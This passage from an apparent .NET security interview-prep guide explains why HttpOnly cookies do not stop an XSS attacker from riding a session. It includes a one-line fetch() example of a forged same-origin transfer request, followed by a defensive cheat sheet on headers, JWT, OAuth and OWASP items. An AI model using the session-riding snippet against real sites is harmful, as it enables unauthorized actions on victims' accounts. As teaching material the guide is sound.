Setting `MapInboundClaims = false` and then wondering why `User.FindFirstValue(ClaimTypes.NameIdentifier)` returns `null` (because the claim is now `"sub"`, not the long XML URI).

---

**Q27. Can `HttpOnly` cookies be stolen by XSS? And if an attacker has XSS, what can they *still* do with an `HttpOnly` cookie?**  
**Difficulty:** Tricky / Follow-up  
**Priority:** Good to Know  

**Interview Answer:**  
No—`HttpOnly` cookies **cannot be read or exfiltrated** by JavaScript (`document.cookie`), so the attacker cannot steal the token to use from their own machine. **However**, if an attacker achieves XSS on your page, they don't *need* to read the cookie: their malicious script executes *inside* the victim's browser and can call `fetch('/api/transfer', { method: 'POST', credentials: 'include' })`—the browser will automatically attach the `HttpOnly` cookie!

**Detailed Explanation:**  
- **What `HttpOnly` Stops:** Offline/remote token theft (attacker cannot copy the session to another device or keep using it after the victim closes the tab).
- **What `HttpOnly` Does NOT Stop:** In-browser **Session Riding** while the XSS payload is active. That is why **XSS prevention (Output Encoding + strict CSP)** is always your primary defense, and `HttpOnly` is your second layer of defense-in-depth.

**Follow-up Questions:**
- *Q: Does an Anti-Forgery token (`X-XSRF-TOKEN`) stop an XSS attacker from making that `fetch()` call?*  
  **A:** No. Unlike a cross-site CSRF attacker, an XSS script runs on the *same origin*, so it can read the `XSRF-TOKEN` cookie or DOM meta tag just like your legitimate Angular/React app.

**Common Mistake:**  
Believing `HttpOnly` cookies make an application "immune to XSS."

---

## Quick Revision Cheat Sheet

### 1. Must-Know Status Codes & Headers
- **`401 Unauthorized`:** Missing or invalid authentication (who are you?).
- **`403 Forbidden`:** Valid authentication, but missing role/claim/policy permission (you can't do this).
- **`429 Too Many Requests`:** Rate limit exceeded.
- **Essential Security Headers:**
  - `Strict-Transport-Security` (HSTS): Force HTTPS.
  - `Content-Security-Policy` (CSP): Block XSS & clickjacking (`frame-ancestors 'none'`).
  - `X-Content-Type-Options: nosniff`: Stop MIME-sniffing.
  - `X-Frame-Options: DENY`: Legacy anti-clickjacking.
  - `Referrer-Policy: strict-origin-when-cross-origin`: Prevent URL/token leakage.

### 2. Core Protocol & Crypto Summary
- **JWT Structure:** `Header.Payload.Signature` (Base64Url-encoded, **signed** via JWS, **not encrypted**).
- **HS256 vs RS256:** HS256 = shared symmetric secret (monolith); RS256 = private key signs, public key via JWKS verifies (OIDC / microservices).
- **OAuth 2.0 vs OIDC:** OAuth 2.0 = Authorization (Access Token); OIDC = Authentication on top of OAuth 2.0 (adds **ID Token** + `openid` scope + `/userinfo`).
- **PKCE:** `code_verifier` (secret) → `SHA256` → `code_challenge`. Protects Authorization Code flow for SPAs/Mobile apps (replaces deprecated Implicit Flow).
- **Hashing vs Encryption vs Encoding:**
  - Passwords → **Argon2id / BCrypt / PBKDF2** (one-way + salt).
  - PII / Secrets at rest → **AES-256-GCM** (two-way + key).
  - Transport format → **Base64 / Base64Url** (no security).

### 3. Cookie Flags & Token Storage
- **`HttpOnly`:** Blocks JS (`document.cookie`) → stops XSS token theft.
- **`Secure`:** HTTPS only.
- **`SameSite`:** `Strict` (no cross-site), `Lax` (default, allows safe top-level GETs), `None` (cross-site allowed, must set `Secure`).
- **SPA Token Storage:** Avoid `localStorage`/`sessionStorage` (XSS risk). Best practice = **BFF (Backend-for-Frontend)** with encrypted `HttpOnly; Secure; SameSite=Lax` cookies + Anti-Forgery (`X-XSRF-TOKEN`).

### 4. OWASP & VAPT Checklist for .NET Interviews
- **SQLi:** Use EF Core LINQ or `FromSql($"...")` (never `FromSqlRaw($"...")` with interpolation).
- **IDOR:** Always filter by `UserId` from `HttpContext.User` or use `IAuthorizationService` resource-based auth.
- **Over-Posting:** Always bind to DTOs, never EF Core entities.
- **XSS:** Context-aware output encoding + CSP + `HttpOnly` cookies.
- **CSRF:** Anti-forgery tokens + `SameSite=Lax/Strict` (required if auth uses cookies).
- **Production Hardening:** `AddServerHeader = false`, `UseExceptionHandler` (no stack traces), explicit CORS origins, Rate Limiting on `/login` & `/otp`, `Url.IsLocalUrl()` for redirects.
